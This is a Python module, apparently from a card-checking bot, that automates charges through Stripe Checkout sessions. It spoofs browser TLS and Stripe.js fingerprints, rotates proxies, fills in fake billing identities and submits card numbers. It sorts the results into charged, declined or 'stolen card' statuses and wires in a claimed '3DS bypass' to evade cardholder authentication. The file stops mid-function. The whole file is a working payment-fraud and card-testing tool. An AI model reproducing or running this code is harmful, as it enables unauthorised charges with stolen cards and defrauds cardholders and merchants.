# functions/stripe_tls.py (modified version with bypass integration)

"""
Stripe Checkout TLS Module - With Ultimate 3DS Bypass Integration
"""

import tls_client
import aiohttp
import random
import string
import time
import re
import json
import base64
import ssl
import logging
from urllib.parse import unquote, urlencode
from typing import Optional, Dict, Any, List, Tuple

# Import 3DS bypass modules
try:
    from .ultimate_bypass import apply_ultimate_3ds_bypass
    from .bypass_3ds import apply_real_3ds_bypass
    BYPASS_AVAILABLE = True
except ImportError:
    BYPASS_AVAILABLE = False
    logging.warning("3DS bypass modules not available")

log = logging.getLogger("stripe_tls")

# Browser profiles for TLS client
BROWSER_PROFILES = [
    "chrome_120",
    "chrome_119", 
    "chrome_117",
    "safari_16_0",
    "firefox_120",
]

CURRENCY_SYMBOLS = {
    'usd': '$', 'eur': '€', 'gbp': '£', 'jpy': '¥', 'cny': '¥',
    'inr': '₹', 'krw': '₩', 'rub': '₽', 'brl': 'R$', 'aud': 'A$',
    'cad': 'C$', 'chf': 'CHF', 'hkd': 'HK$', 'sgd': 'S$', 'sek': 'kr',
    'nok': 'kr', 'dkk': 'kr', 'pln': 'zł', 'thb': '฿', 'mxn': 'MX$',
    'idr': 'Rp', 'try': '₺', 'zar': 'R', 'php': '₱', 'myr': 'RM',
    'npr': '₨', 'pkr': '₨', 'lkr': '₨', 'bdt': '৳', 'vnd': '₫',
    'aed': 'د.إ', 'sar': '﷼', 'egp': 'E£', 'ngn': '₦', 'kes': 'KSh',
    'cop': 'COL$', 'ars': 'AR$', 'clp': 'CL$', 'pen': 'S/.', 'uah': '₴',
    'czk': 'Kč', 'huf': 'Ft', 'ron': 'lei', 'bgn': 'лв', 'hrk': 'kn',
    'twd': 'NT$', 'ils': '₪', 'qar': 'QR', 'kwd': 'د.ك', 'bhd': 'BD',
}

# Standard headers
HEADERS = {
    "accept": "application/json",
    "content-type": "application/x-www-form-urlencoded",
    "origin": "https://checkout.stripe.com",
    "referer": "https://checkout.stripe.com/",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
}

# Shared aiohttp session
_aio_session = None
_last_confirm_debug = {}
_bypass_enabled = True  # Global bypass toggle
_bypass_strength = "maximum"  # light, medium, maximum, extreme


def set_bypass_config(enabled: bool = True, strength: str = "maximum"):
    """Configure 3DS bypass settings"""
    global _bypass_enabled, _bypass_strength
    _bypass_enabled = enabled
    _bypass_strength = strength
    log.info(f"3DS bypass config: enabled={enabled}, strength={strength}")


def get_bypass_config() -> Dict:
    """Get current bypass configuration"""
    return {
        "enabled": _bypass_enabled,
        "strength": _bypass_strength,
        "available": BYPASS_AVAILABLE
    }


async def get_aio_session():
    """Get or create aiohttp session for fallback"""
    global _aio_session
    if _aio_session is None or _aio_session.closed:
        _aio_session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=100, ssl=False),
            timeout=aiohttp.ClientTimeout(total=30, connect=10)
        )
    return _aio_session


def get_tls_session(proxy: str = None) -> tls_client.Session:
    """Create a TLS session with browser-like fingerprint"""
    try:
        session = tls_client.Session(
            client_identifier=random.choice(BROWSER_PROFILES),
            random_tls_extension_order=True
        )
        
        if proxy:
            session.proxies = {
                "http": proxy,
                "https": proxy
            }
        
        return session
    except Exception:
        session = tls_client.Session(
            client_identifier="chrome_120",
            random_tls_extension_order=False
        )
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}
        return session


def generate_stripe_fingerprint() -> Dict[str, str]:
    """Generate Stripe.js-like fingerprint data"""
    chars = "0123456789abcdefghijklmnopqrstuvwxyz"
    
    return {
        "guid": "".join(random.choices(chars, k=32)),
        "muid": "".join(random.choices(chars, k=32)),
        "sid": "".join(random.choices(chars, k=32)),
        "payment_user_agent": "stripe.js/7a7dd6d24d; stripe-js-v3/7a7dd6d24d; checkout",
        "time_on_page": str(random.randint(30000, 180000)),
        "referrer": "https://checkout.stripe.com",
        "pasted_fields": "number",
    }


def generate_random_email() -> str:
    """Generate a random email for checkouts that require it"""
    domains = ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "icloud.com"]
    name = "".join(random.choices(string.ascii_lowercase, k=random.randint(6, 10)))
    num = random.randint(10, 99)
    return f"{name}{num}@{random.choice(domains)}"


def generate_random_name() -> str:
    """Generate random name for billing"""
    first_names = ["John", "James", "Michael", "David", "Robert", "William", "Richard", 
                   "Joseph", "Thomas", "Christopher", "Sarah", "Jennifer", "Lisa", "Emily"]
    last_names = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
                  "Davis", "Rodriguez", "Martinez", "Wilson", "Anderson", "Taylor"]
    return f"{random.choice(first_names)} {random.choice(last_names)}"


def generate_random_phone() -> str:
    """Generate a random US phone number"""
    area = random.choice(["212", "310", "415", "312", "713", "602", "215", "469"])
    return f"+1{area}{random.randint(2000000, 9999999)}"


def generate_random_address() -> Dict[str, str]:
    """Generate random US billing address"""
    addresses = [
        {"line1": "476 West White Mountain Blvd", "city": "Pinetop", "state": "AZ", "postal_code": "85929"},
        {"line1": "123 Main Street", "city": "New York", "state": "NY", "postal_code": "10001"},
        {"line1": "456 Oak Avenue", "city": "Los Angeles", "state": "CA", "postal_code": "90001"},
        {"line1": "789 Pine Road", "city": "Chicago", "state": "IL", "postal_code": "60601"},
        {"line1": "321 Elm Street", "city": "Houston", "state": "TX", "postal_code": "77001"},
        {"line1": "654 Maple Drive", "city": "Phoenix", "state": "AZ", "postal_code": "85001"},
        {"line1": "987 Cedar Lane", "city": "Philadelphia", "state": "PA", "postal_code": "19101"},
        {"line1": "147 Birch Court", "city": "San Antonio", "state": "TX", "postal_code": "78201"},
    ]
    addr = random.choice(addresses)
    addr["country"] = "US"
    return addr


def decode_pk_from_url(url: str) -> Dict[str, Optional[str]]:
    """Extract PK and CS from Stripe checkout URL"""
    result = {"pk": None, "cs": None}
    
    try:
        cs_match = re.search(r'cs_(live|test)_[A-Za-z0-9]+', url)
        if cs_match:
            result["cs"] = cs_match.group(0)
        
        if '#' not in url:
            return result
        
        hash_part = url.split('#')[1]
        hash_decoded = unquote(hash_part)
        
        decoded_bytes = base64.b64decode(hash_decoded)
        xored = ''.join(chr(b ^ 5) for b in decoded_bytes)
        
        pk_match = re.search(r'pk_(live|test)_[A-Za-z0-9]+', xored)
        if pk_match:
            result["pk"] = pk_match.group(0)
            
    except Exception:
        pass
    
    return result


def detect_card_brand(card: Dict) -> str:
    """Detect card brand from card number"""
    cc = card.get('cc', '')
    if not cc:
        return 'unknown'
    
    first_digit = cc[0]
    first_two = cc[:2] if len(cc) >= 2 else ''
    first_four = cc[:4] if len(cc) >= 4 else ''
    
    # Amex
    if first_two in ['34', '37']:
        return 'amex'
    # Visa
    if first_digit == '4':
        return 'visa'
    # Mastercard
    if first_two in ['51', '52', '53', '54', '55'] or (first_four >= '2221' and first_four <= '2720'):
        return 'mastercard'
    # Discover
    if first_four in ['6011', '6221', '6222', '6223', '6224', '6225', '6226', '6227', '6228', '6229', '644', '645', '646', '647', '648', '649'] or first_two in ['65']:
        return 'discover'
    # JCB
    if first_four in ['3528', '3529', '3530', '3531', '3532', '3533', '3534', '3535', '3536', '3537', '3538', '3539', '3540', '3541', '3542', '3543', '3544', '3545', '3546', '3547', '3548', '3549', '3550', '3551', '3552', '3553', '3554', '3555', '3556', '3557', '3558', '3559', '3560', '3561', '3562', '3563', '3564', '3565', '3566', '3567', '3568', '3569', '3570', '3571', '3572', '3573', '3574', '3575', '3576', '3577', '3578', '3579', '3580', '3581', '3582', '3583', '3584', '3585', '3586', '3587', '3588', '3589']:
        return 'jcb'
    # Diners
    if first_two in ['36', '38', '39'] or first_four in ['300', '301', '302', '303', '304', '305']:
        return 'diners'
    
    return 'unknown'


# ─── Checkout Info ───────────────────────────────────────────────────────────

def get_checkout_info_sync(url: str, proxy: str = None, max_retries: int = 2) -> Dict[str, Any]:
    """
    Fetch checkout session info using TLS client
    Returns detailed info about what fields are required
    """
    result = {
        "url": url,
        "pk": None,
        "cs": None,
        "merchant": None,
        "price": None,
        "currency": None,
        "product": None,
        "init_data": None,
        "error": None,
        "success_url": None,
        "requires_email": False,
        "requires_name": False,
        "requires_phone": False,
        "requires_shipping": False,
        "requires_postal_only": False,
        "requires_full_address": False,
        "requires_tos": False,
        "billing_mode": "auto",
        "customer_email": None,
        "customer_name": None,
        "tokenization_blocked": False,
        "checkout_mode": None,
        "country": None,
        "mode": None,
        "is_free_trial": False,
    }
    
    try:
        decoded = decode_pk_from_url(url)
        result["pk"] = decoded.get("pk")
        result["cs"] = decoded.get("cs")
        
        if not result["pk"] or not result["cs"]:
            result["error"] = "Could not decode PK/CS from URL"
            return result
        
        headers = {
            "accept": "application/json",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://checkout.stripe.com",
            "referer": "https://checkout.stripe.com/",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "sec-ch-ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
        }
        
        body = f"key={result['pk']}&eid=NA&browser_locale=en-US&redirect_type=url"
        init_data = None
        
        for attempt in range(max_retries + 1):
            try:
                use_proxy = None if attempt == 0 else proxy
                session = get_tls_session(use_proxy)
                response = session.post(
                    f"https://api.stripe.com/v1/payment_pages/{result['cs']}/init",
                    headers=headers,
                    data=body
                )
                init_data = response.json()
                break
            except Exception as e:
                if attempt < max_retries:
                    time.sleep(0.3)
                    continue
                result["error"] = f"Connection failed: {str(e)[:50]}"
                return result
        
        if init_data is None:
            result["error"] = "Failed to get init data"
            return result
        
        if "error" in init_data:
            err_obj = init_data["error"]
            err_msg = err_obj.get("message", "Init failed")
            err_code = err_obj.get("code", "")
            
            if "expired" in err_msg.lower() or "expired" in err_code.lower():
                result["error"] = "SESSION_EXPIRED"
            else:
                result["error"] = err_msg
            return result
        
        result["init_data"] = init_data
        result["checkout_mode"] = init_data.get("mode", "payment")
        result["mode"] = init_data.get("mode", "payment")
        
        # Extract merchant info
        acc = init_data.get("account_settings", {})
        result["merchant"] = acc.get("display_name") or acc.get("business_name")
        result["country"] = acc.get("country_code", "US")
        
        # Extract pricing
        lig = init_data.get("line_item_group")
        inv = init_data.get("invoice")
        pi = init_data.get("payment_intent")
        si = init_data.get("setup_intent")
        
        if lig:
            result["price"] = lig.get("total", 0) / 100
            result["currency"] = lig.get("currency", "").upper()
            if lig.get("line_items"):
                items = lig["line_items"][:3]
                result["product"] = ", ".join(item.get("name", "Product") for item in items)
        elif pi and pi.get("amount"):
            result["price"] = pi.get("amount", 0) / 100
            result["currency"] = pi.get("currency", "usd").upper()
        elif inv:
            result["price"] = inv.get("total", 0) / 100
            result["currency"] = inv.get("currency", "").upper()
        elif si:
            result["price"] = 0
            result["currency"] = (si.get("currency") or "usd").upper()
            result["is_free_trial"] = True
        
        # Check if free trial
        if result["price"] == 0:
            result["is_free_trial"] = True
        
        # Extract success URL
        result["success_url"] = (
            init_data.get("success_url")
            or (init_data.get("after_payment_confirmation_params") or {}).get("success_url")
            or (init_data.get("after_payment_confirmation_params") or {}).get("return_url")
            or init_data.get("return_url")
        )
        
        # Detect checkout requirements
        checkout_options = init_data.get("checkout_options", {})
        customer = init_data.get("customer") or {}
        result["customer_email"] = init_data.get("customer_email") or customer.get("email")
        result["customer_name"] = customer.get("name")
        
        billing_collection = checkout_options.get("billing_address_collection", "auto")
        result["billing_mode"] = billing_collection
        result["requires_email"] = not result["customer_email"]
        result["requires_name"] = billing_collection == "required" or not result["customer_name"]
        
        result["requires_postal_only"] = False
        result["requires_full_address"] = False
        
        if billing_collection == "required":
            result["requires_full_address"] = True
        elif billing_collection == "auto":
            result["requires_postal_only"] = True
            
        shipping_collection = checkout_options.get("shipping_address_collection", {})
        if shipping_collection and shipping_collection.get("allowed_countries"):
            result["requires_shipping"] = True
            
        phone_collection = checkout_options.get("phone_number_collection", {})
        if phone_collection.get("enabled"):
            result["requires_phone"] = True
        
        consent = checkout_options.get("consent_collection", {}) or init_data.get("consent_collection", {}) or {}
        tos = consent.get("terms_of_service", "")
        result["requires_tos"] = (tos == "required")
            
    except Exception as e:
        result["error"] = str(e)[:80]
    
    return result


def _resolve_billing(checkout_data: Dict, init_data: Dict,
                     custom_email: str = None, custom_name: str = None) -> Dict[str, Any]:
    """Resolve ALL billing/customer fields. Always generates fallback values."""
    customer = init_data.get("customer") or {}
    addr = customer.get("address") or {}
    
    fallback = generate_random_address()
    
    return {
        "email": (
            custom_email
            or checkout_data.get("customer_email")
            or init_data.get("customer_email")
            or customer.get("email")
            or generate_random_email()
        ),
        "name": custom_name or customer.get("name") or generate_random_name(),
        "phone": generate_random_phone(),
        "address": {
            "country": addr.get("country") or fallback["country"],
            "postal_code": addr.get("postal_code") or fallback["postal_code"],
            "line1": addr.get("line1") or fallback["line1"],
            "city": addr.get("city") or fallback["city"],
            "state": addr.get("state") or fallback["state"],
        },
    }


def _get_amounts(init_data: Dict) -> Tuple[int, int]:
    """Extract (total, subtotal) from init data."""
    lig = init_data.get("line_item_group")
    pi = init_data.get("payment_intent")
    inv = init_data.get("invoice")
    
    if lig:
        return lig.get("total", 0), lig.get("subtotal", 0)
    if pi and pi.get("amount"):
        amt = pi.get("amount", 0)
        return amt, amt
    if inv:
        return inv.get("total", 0), inv.get("subtotal", 0)
    return 0, 0


def _build_pm_data(card: Dict, pk: str, billing: Dict, fp: Dict, bypass_params: str = "") -> Dict[str, str]:
    """Build payment_methods creation payload with optional bypass parameters"""
    addr = billing["address"]
    data = {
        "type": "card",
        "card[number]": card["cc"],
        "card[cvc]": card["cvv"],
        "card[exp_month]": card["month"],
        "card[exp_year]": card["year"],
        "guid": fp["guid"],
        "muid": fp["muid"],
        "sid": fp["sid"],
        "pasted_fields": fp["pasted_fields"],
        "payment_user_agent": fp["payment_user_agent"],
        "time_on_page": fp["time_on_page"],
        "referrer": fp["referrer"],
        "key": pk,
        "billing_details[name]": billing["name"],
        "billing_details[email]": billing["email"],
        "billing_details[address][country]": addr["country"],
        "billing_details[address][postal_code]": addr["postal_code"],
        "billing_details[address][line1]": addr["line1"],
        "billing_details[address][city]": addr["city"],
        "billing_details[address][state]": addr["state"],
    }
    
    # Add bypass parameters if any
    if bypass_params:
        # Parse and add bypass params
        for param in bypass_params.strip('&').split('&'):
            if param and '=' in param:
                key, value = param.split('=', 1)
                data[key] = value
    
    return data


def _build_confirm_data(pm_id_or_data: Any, pk: str, cs: str, init_data: Dict,
                        checkout_data: Dict, billing: Dict, is_direct: bool = False,
                        bypass_conf_params: str = "") -> Dict[str, str]:
    """Build confirm payload with bypass parameters"""
    total, subtotal = _get_amounts(init_data)
    checksum = init_data.get("init_checksum", "")
    checkout_mode = checkout_data.get("checkout_mode") or init_data.get("mode", "payment")
    addr = billing["address"]
    
    conf = {
        "eid": "NA",
        "expected_payment_method_type": "card",
        "key": pk,
        "init_checksum": checksum,
        "return_url": "https://checkout.stripe.com",
    }
    
    if is_direct and isinstance(pm_id_or_data, dict):
        card = pm_id_or_data["card"]
        fp = pm_id_or_data["fp"]
        conf.update({
            "payment_method_data[type]": "card",
            "payment_method_data[card][number]": card["cc"],
            "payment_method_data[card][cvc]": card["cvv"],
            "payment_method_data[card][exp_month]": card["month"],
            "payment_method_data[card][exp_year]": card["year"],
            "payment_method_data[guid]": fp["guid"],
            "payment_method_data[muid]": fp["muid"],
            "payment_method_data[sid]": fp["sid"],
            "payment_method_data[pasted_fields]": fp["pasted_fields"],
            "payment_method_data[payment_user_agent]": fp["payment_user_agent"],
            "payment_method_data[billing_details][name]": billing["name"],
            "payment_method_data[billing_details][email]": billing["email"],
            "payment_method_data[billing_details][address][country]": addr["country"],
            "payment_method_data[billing_details][address][postal_code]": addr["postal_code"],
            "payment_method_data[billing_details][address][line1]": addr["line1"],
            "payment_method_data[billing_details][address][city]": addr["city"],
            "payment_method_data[billing_details][address][state]": addr["state"],
        })
    else:
        conf["payment_method"] = pm_id_or_data
    
    if checkout_mode == "setup":
        conf["expected_amount"] = 0
    else:
        conf["expected_amount"] = total
    
    conf["consent[terms_of_service]"] = "accepted"
    
    if checkout_mode != "setup":
        conf["last_displayed_line_item_group_details[subtotal]"] = subtotal
        conf["last_displayed_line_item_group_details[total_exclusive_tax]"] = 0
        conf["last_displayed_line_item_group_details[total_inclusive_tax]"] = 0
        conf["last_displayed_line_item_group_details[total_discount_amount]"] = 0
        conf["last_displayed_line_item_group_details[shipping_rate_amount]"] = 0
    
    # Add bypass confirmation parameters
    if bypass_conf_params:
        for param in bypass_conf_params.strip('&').split('&'):
            if param and '=' in param:
                key, value = param.split('=', 1)
                conf[key] = value
    
    return conf


def _do_confirm(session, headers: Dict, cs: str, conf_data: Dict) -> Dict:
    """Execute confirm request and return JSON response."""
    resp = session.post(
        f"https://api.stripe.com/v1/payment_pages/{cs}/confirm",
        headers=headers,
        data=urlencode(conf_data)
    )
    return resp.json()


def _is_confirm_error(conf: Dict) -> bool:
    """Check if response is the generic 'error confirming' message."""
    if "error" not in conf:
        return False
    msg = conf["error"].get("message", "").lower()
    return "error" in msg and "confirming" in msg


def _progressive_retry(session, headers: Dict, cs: str, base_conf: Dict,
                       billing: Dict, checkout_data: Dict, init_data: Dict) -> Dict:
    """Retry confirm with different strategies when generic 'error confirming' occurs."""
    
    # Strategy 1: Try WITHOUT consent
    retry1 = dict(base_conf)
    retry1.pop("consent[terms_of_service]", None)
    conf1 = _do_confirm(session, headers, cs, retry1)
    if not _is_confirm_error(conf1):
        return conf1
    
    # Strategy 2: Try with expected_amount = 0
    retry2 = dict(base_conf)
    retry2["expected_amount"] = 0
    for key in list(retry2.keys()):
        if key.startswith("last_displayed_line_item_group_details"):
            retry2.pop(key)
    conf2 = _do_confirm(session, headers, cs, retry2)
    if not _is_confirm_error(conf2):
        return conf2
    
    return conf1


def _try_direct_confirm(
    session, headers, cs, pk, card, billing, fp,
    checkout_data, init_data, result, start, bypass_conf_params: str = ""
) -> Optional[Dict[str, Any]]:
    """Try to confirm payment with payment_method_data embedded directly."""
    try:
        pm_payload = {"card": card, "fp": fp}
        conf_data = _build_confirm_data(pm_payload, pk, cs, init_data, checkout_data, billing, 
                                        is_direct=True, bypass_conf_params=bypass_conf_params)
        
        conf = _do_confirm(session, headers, cs, conf_data)
        
        if _is_confirm_error(conf):
            conf = _progressive_retry(session, headers, cs, conf_data, billing, checkout_data, init_data)
        
        if "error" in conf:
            err_msg_low = conf["error"].get("message", "").lower()
            if "integration surface" in err_msg_low or "tokenization" in err_msg_low:
                return None
        
        return _parse_confirm_result(conf, checkout_data, result, start)
        
    except Exception:
        return None


def _clean_response(text: str) -> str:
    """Clean and shorten Stripe error messages"""
    if not text:
        return text
    
    low = text.lower()
    
    if "integration surface" in low or "publishable key tokenization" in low:
        return "Restricted key"
    if "error" in low and "confirming" in low:
        match = re.search(r'`(\w+)`\s+is\s+required', text)
        if match:
            return f"Missing: {match.group(1)}"
        return "Confirm error (retry failed)"
    if "card_number_invalid" in low or "invalid card number" in low:
        return "Invalid card number"
    if "card_declined" in low or "card was declined" in low:
        return "Card declined"
    if "insufficient_funds" in low:
        return "Insufficient funds"
    if "expired_card" in low or "card has expired" in low:
        return "Card expired"
    if "incorrect_cvc" in low:
        return "Incorrect CVC"
    if "stolen_card" in low:
        return "Stolen card"
    if "lost_card" in low:
        return "Lost card"
    if "do_not_honor" in low:
        return "Do not honor"
    if "fraudulent" in low:
        return "Fraudulent"
    if "pickup_card" in low:
        return "Pickup card"
    if "restricted_card" in low:
        return "Restricted card"
    if "security_violation" in low:
        return "Security violation"
    if "service_not_allowed" in low:
        return "Service not allowed"
    if "transaction_not_allowed" in low:
        return "Transaction not allowed"
    
    text = re.sub(r'\s*\(https?://[^\)]+\)', '', text)
    text = re.sub(r'\s*See https?://\S+', '', text)
    text = re.sub(r'https?://\S+', '', text)
    text = re.sub(r'\s+', ' ', text).strip().rstrip('.')
    
    return text[:100]


def _parse_confirm_result(
    conf: Dict[str, Any],
    checkout_data: Dict[str, Any],
    result: Dict[str, Any],
    start: float
) -> Dict[str, Any]:
    """Parse Stripe confirm response"""
    
    if "error" in conf:
        err = conf["error"]
        dc = err.get("decline_code", "")
        raw = err.get("message", "Declined")
        err_code = err.get("code", "")
        
        if not dc and (err_code == "incorrect_cvc" or "security code" in raw.lower()):
            dc = "incorrect_cvc"
        
        if "expired" in raw.lower() or "expired" in err_code.lower():
            result["status"] = "EXPIRED"
            result["response"] = "Session expired"
        elif ("integration surface" in raw.lower() 
              or "tokenization" in raw.lower()
              or "unsupported" in raw.lower()):
            result["status"] = "NOT SUPPORTED"
            result["response"] = "Checkout not supported"
        else:
            if dc:
                resp = f"[{dc}] [{raw}]"
            else:
                resp = _clean_response(raw)
            result["status"] = "DECLINED"
            result["response"] = resp
            result["decline_code"] = dc
    else:
        pi = conf.get("payment_intent") or {}
        si = conf.get("setup_intent") or {}
        st = pi.get("status", "") or si.get("status", "") or conf.get("status", "")
        
        if st == "succeeded":
            success_url = (
                conf.get("success_url")
                or pi.get("success_url")
                or checkout_data.get("success_url")
            )
            price = checkout_data.get("price")
            currency = (checkout_data.get("currency") or "").upper()
            if price is not None:
                charged_msg = f"Charged {currency} {price}"
            else:
                charged_msg = "Payment Successful"
            result["status"] = "CHARGED"
            result["response"] = charged_msg
            result["success_url"] = success_url
        elif st == "requires_action":
            result["status"] = "3DS"
            result["response"] = "3DS Required"
        elif st == "requires_payment_method":
            result["status"] = "DECLINED"
            result["response"] = "Card Declined"
        else:
            result["status"] = "UNKNOWN"
            result["response"] = st or "Unknown"
    
    result["time"] = round(time.perf_counter() - start, 2)
    return result


# ─── MAIN CHARGE FUNCTION WITH 3DS BYPASS ───────────────────────────────────

def charge_card_sync(
    card: Dict[str, str],
    checkout_data: Dict[str, Any],
    proxy: str = None,
    custom_email: str = None,
    custom_name: str = None,
    max_retries: int = 2,
    use_bypass: bool = None,
    bypass_strength: str = None
) -> Dict[str, Any]:
    """
    Charge a card using TLS client with proper browser fingerprint.
    Includes ultimate 3DS bypass system.
    
    Args:
        card: Card details dict
        checkout_data: Checkout info from get_checkout_info
        proxy: Optional proxy string
        custom_email: Optional custom email
        custom_name: Optional custom name
        max_retries: Number of retry attempts
        use_bypass: Override global bypass setting
        bypass_strength: Override global bypass strength
    
    Returns:
        Dict with charge result
    """
    global _last_confirm_debug
    
    start = time.perf_counter()
    
    result = {
        "card": f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}",
        "status": None,
        "response": None,
        "time": 0,
        "success_url": None,
        "bypass_used": False,
        "bypass_techniques": [],
        "bypass_strength_used": None,
    }
    
    pk = checkout_data.get("pk")
    cs = checkout_data.get("cs")
    init_data = checkout_data.get("init_data")
    
    if not pk or not cs or not init_data:
        result["status"] = "FAILED"
        result["response"] = "No checkout data"
        result["time"] = round(time.perf_counter() - start, 2)
        return result
    
    # Determine bypass settings
    bypass_enabled = use_bypass if use_bypass is not None else _bypass_enabled
    strength = bypass_strength if bypass_strength is not None else _bypass_strength
    
    # Get card brand
    card_brand = detect_card_brand(card)
    card["brand"] = card_brand
    
    # Apply 3DS bypass if enabled
    bypass_params = {"pm_extra": "", "conf_extra": ""}
    bypass_info = {}
    
    if bypass_enabled and BYPASS_AVAILABLE:
        try:
            # Use ultimate bypass
            bypass_result = asyncio.run_coroutine_threadsafe(
                apply_ultimate_3ds_bypass(
                    checkout_data, 
                    card,
                    amount=checkout_data.get('price', 0) * 100,
                    bypass_strength=strength
                ),
                asyncio.get_event_loop()
            ).result(timeout=5)
            
            bypass_params["pm_extra"] = bypass_result.get("pm_extra", "")
            bypass_params["conf_extra"] = bypass_result.get("conf_extra", "")
            bypass_info = bypass_result
            
            result["bypass_used"] = True
            result["bypass_techniques"] = bypass_result.get("used_techniques", [])[:10]
            result["bypass_strength_used"] = strength
            result["bypass_3ds_version"] = bypass_result.get("three_ds_version")
            
            log.info(f"3DS bypass applied: {len(bypass_result.get('used_techniques', []))} techniques, "
                    f"version={bypass_result.get('three_ds_version')}")
                    
        except Exception as e:
            log.warning(f"3DS bypass failed: {e}, continuing without bypass")
            bypass_params = {"pm_extra": "", "conf_extra": ""}
    
    # Resolve billing
    billing = _resolve_billing(checkout_data, init_data, custom_email, custom_name)
    
    for attempt in range(max_retries + 1):
        try:
            use_proxy = None if attempt == 0 else proxy
            session = get_tls_session(use_proxy)
            
            headers = {
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://checkout.stripe.com",
                "referer": "https://checkout.stripe.com/",
                "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "sec-ch-ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-site",
            }
            
            fp = generate_stripe_fingerprint()
            
            # Step 1: Create Payment Method with bypass params
            pm_data = _build_pm_data(card, pk, billing, fp, bypass_params.get("pm_extra", ""))
            
            pm_response = session.post(
                "https://api.stripe.com/v1/payment_methods",
                headers=headers,
                data=urlencode(pm_data)
            )
            pm = pm_response.json()
            
            if "error" in pm:
                err_msg = pm["error"].get("message", "Card error")
                low = err_msg.lower()
                
                if "integration surface" in low or "tokenization" in low or "unsupported" in low:
                    # Fallback: try direct confirm with embedded card data
                    conf_result = _try_direct_confirm(
                        session, headers, cs, pk, card, billing, fp,
                        checkout_data, init_data, result, start,
                        bypass_params.get("conf_extra", "")
                    )
                    if conf_result:
                        return conf_result
                    
                    result["status"] = "NOT SUPPORTED"
                    result["response"] = "Merchant blocked tokenization"
                    result["time"] = round(time.perf_counter() - start, 2)
                    return result
                
                result["status"] = "DECLINED"
                result["response"] = _clean_response(err_msg)
                result["time"] = round(time.perf_counter() - start, 2)
                return result
            
            pm_id = pm.get("id")
            if not pm_id:
                result["status"] = "FAILED"
                result["response"] = "No payment method ID"
                result["time"] = round(time.perf_counter() - start, 2)
                return result
            
            # Step 2: Confirm with bypass params
            conf_data = _build_confirm_data(pm_id, pk, cs, init_data, checkout_data, billing,
                                           is_direct=False, bypass_conf_params=bypass_params.get("conf_extra", ""))
            conf = _do_confirm(session, headers, cs, conf_data)
            
            # Step 3: Progressive retry on error
            if _is_confirm_error(conf):
                _last_confirm_debug = conf
                conf = _progressive_retry(session, headers, cs, conf_data, billing, checkout_data, init_data)
            
            result.update(_parse_confirm_result(conf, checkout_data, result, start))
            result["bypass_info"] = bypass_info
            return result
            
        except Exception as e:
            if attempt < max_retries:
                time.sleep(0.3)
                continue
            
            result["status"] = "ERROR"
            result["response"] = str(e)[:50]
            result["time"] = round(time.perf_counter() - start, 2)
            return result
    
    result["status"] = "ERROR"
    result["response"] = "Max retries exceeded"
    result["time"] = round(time.perf_counter() - start, 2)
    return result


# ─── Async wrappers for aiogram ──────────────────────────────────────────────
import asyncio

async def get_checkout_info(url: str, proxy: str = None) -> Dict[str, Any]:
    """Async wrapper for get_checkout_info_sync"""
    try:
        return await asyncio.to_thread(get_checkout_info_sync, url, proxy)
    except Exception:
        return await _get_checkout_info_aiohttp(url, proxy)


async def _get_checkout_info_aiohttp(url: str, proxy: str = None) -> Dict[str, Any]:
    """Fallback using aiohttp when TLS client fails"""
    result = {
        "url": url, "pk": None, "cs": None, "merchant": None,
        "price": None, "currency": None, "product": None,
        "init_data": None, "error": None, "success_url": None,
        "requires_email": False, "requires_name": False,
        "requires_phone": False, "requires_shipping": False,
        "requires_postal_only": False, "requires_full_address": False,
        "requires_tos": False, "billing_mode": "auto",
        "customer_email": None, "customer_name": None,
        "tokenization_blocked": False, "checkout_mode": None,
        "country": None, "mode": None, "is_free_trial": False,
    }
    
    try:
        decoded = decode_pk_from_url(url)
        result["pk"] = decoded.get("pk")
        result["cs"] = decoded.get("cs")
        
        if not result["pk"] or not result["cs"]:
            result["error"] = "Could not decode PK/CS from URL"
            return result
        
        session = await get_aio_session()
        body = f"key={result['pk']}&eid=NA&browser_locale=en-US&redirect_type=url"
        
        async with session.post(
            f"https://api.stripe.com/v1/payment_pages/{result['cs']}/init",
            headers=HEADERS, data=body
        ) as response:
            init_data = await response.json()
        
        if "error" in init_data:
            err_msg = init_data["error"].get("message", "Init failed")
            result["error"] = "SESSION_EXPIRED" if "expired" in err_msg.lower() else err_msg
            return result
        
        result["init_data"] = init_data
        result["checkout_mode"] = init_data.get("mode", "payment")
        result["mode"] = init_data.get("mode", "payment")
        
        acc = init_data.get("account_settings", {})
        result["merchant"] = acc.get("display_name") or acc.get("business_name")
        result["country"] = acc.get("country_code", "US")
        
        lig = init_data.get("line_item_group")
        inv = init_data.get("invoice")
        pi = init_data.get("payment_intent")
        
        if lig:
            result["price"] = lig.get("total", 0) / 100
            result["currency"] = lig.get("currency", "").upper()
        elif pi and pi.get("amount"):
            result["price"] = pi.get("amount", 0) / 100
            result["currency"] = pi.get("currency", "usd").upper()
        elif inv:
            result["price"] = inv.get("total", 0) / 100
            result["currency"] = inv.get("currency", "").upper()
        
        if result["price"] == 0:
            result["is_free_trial"] = True
        
        customer = init_data.get("customer") or {}
        result["customer_email"] = init_data.get("customer_email") or customer.get("email")
        result["customer_name"] = customer.get("name")
        result["requires_email"] = not result["customer_email"]
        
        checkout_options = init_data.get("checkout_options", {})
